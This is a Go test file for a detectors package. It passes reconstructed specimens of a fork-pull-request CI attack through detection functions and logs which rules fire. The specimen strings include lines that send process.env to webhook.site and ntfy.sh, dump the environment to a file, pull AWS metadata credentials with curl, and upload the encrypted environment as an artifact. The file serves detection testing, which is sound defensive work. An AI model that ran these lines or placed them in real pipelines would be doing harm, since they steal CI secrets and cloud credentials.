package detectors

import "testing"

// TestArc4_CIForkPRSpecimens — SafeDep/StepSecurity fork-PR CI attack
// (thehackernews 2026-12-21: unmerged PRs ran attacker code in CI/preview
// builds; capture-secret.cjs / _env_check.cjs / encrypted artifact uploads
// to webhook.site and ntfy.sh). Specimens reconstructed from the published
// payload descriptions. The matrix log is the coverage receipt.
func TestArc4_CIForkPRSpecimens(t *testing.T) {
	specs := []struct{ name, text string }{
		{"capture-secret-env-dump", "const vars = Object.keys(process.env).map(k => `${k}=${process.env[k]}`);"},
		{"capture-secret-upload", "fetch('https://webhook.site/abc123', {method:'POST', body: JSON.stringify(envDump)});"},
		{"ntfy-exfil", "axios.post('https://ntfy.sh/topic-xyz', JSON.stringify(process.env));"},
		{"env-check-filename", "require('fs').writeFileSync('_env_check.cjs', Object.entries(process.env).join('\\n'));"},
		{"aws-metadata-cred-pull", "curl http://169.254.169.254/latest/meta-data/iam/security-credentials/ -o creds.json"},
		{"encrypted-artifact-upload", "const enc = crypto.publicEncrypt(RSA_KEY, Buffer.from(JSON.stringify(process.env))); await artifact.uploadArtifact('logs', [enc]);"},
		// benign control: ordinary CI env use
		{"benign-env-print", "console.log('NODE_VERSION:', process.env.NODE_VERSION);"},
	}
	t.Log("=== CI FORK-PR SPECIMEN MATRIX ===")
	for _, s := range specs {
		mr, _ := DetectAllWithResults(s.text)
		fired := make([]string, 0)
		for _, m := range mr {
			fired = append(fired, m.Category)
		}
		// task-control and trap layers too (path-gated; use workflow path)
		for _, m := range DetectTrapInFile(".github/workflows/ci.yml", s.text) {
			fired = append(fired, m.Category)
		}
		if len(fired) == 0 {
			fired = append(fired, "(none)")
		}
		t.Logf("specimen %s => %v", s.name, fired)
	}
}
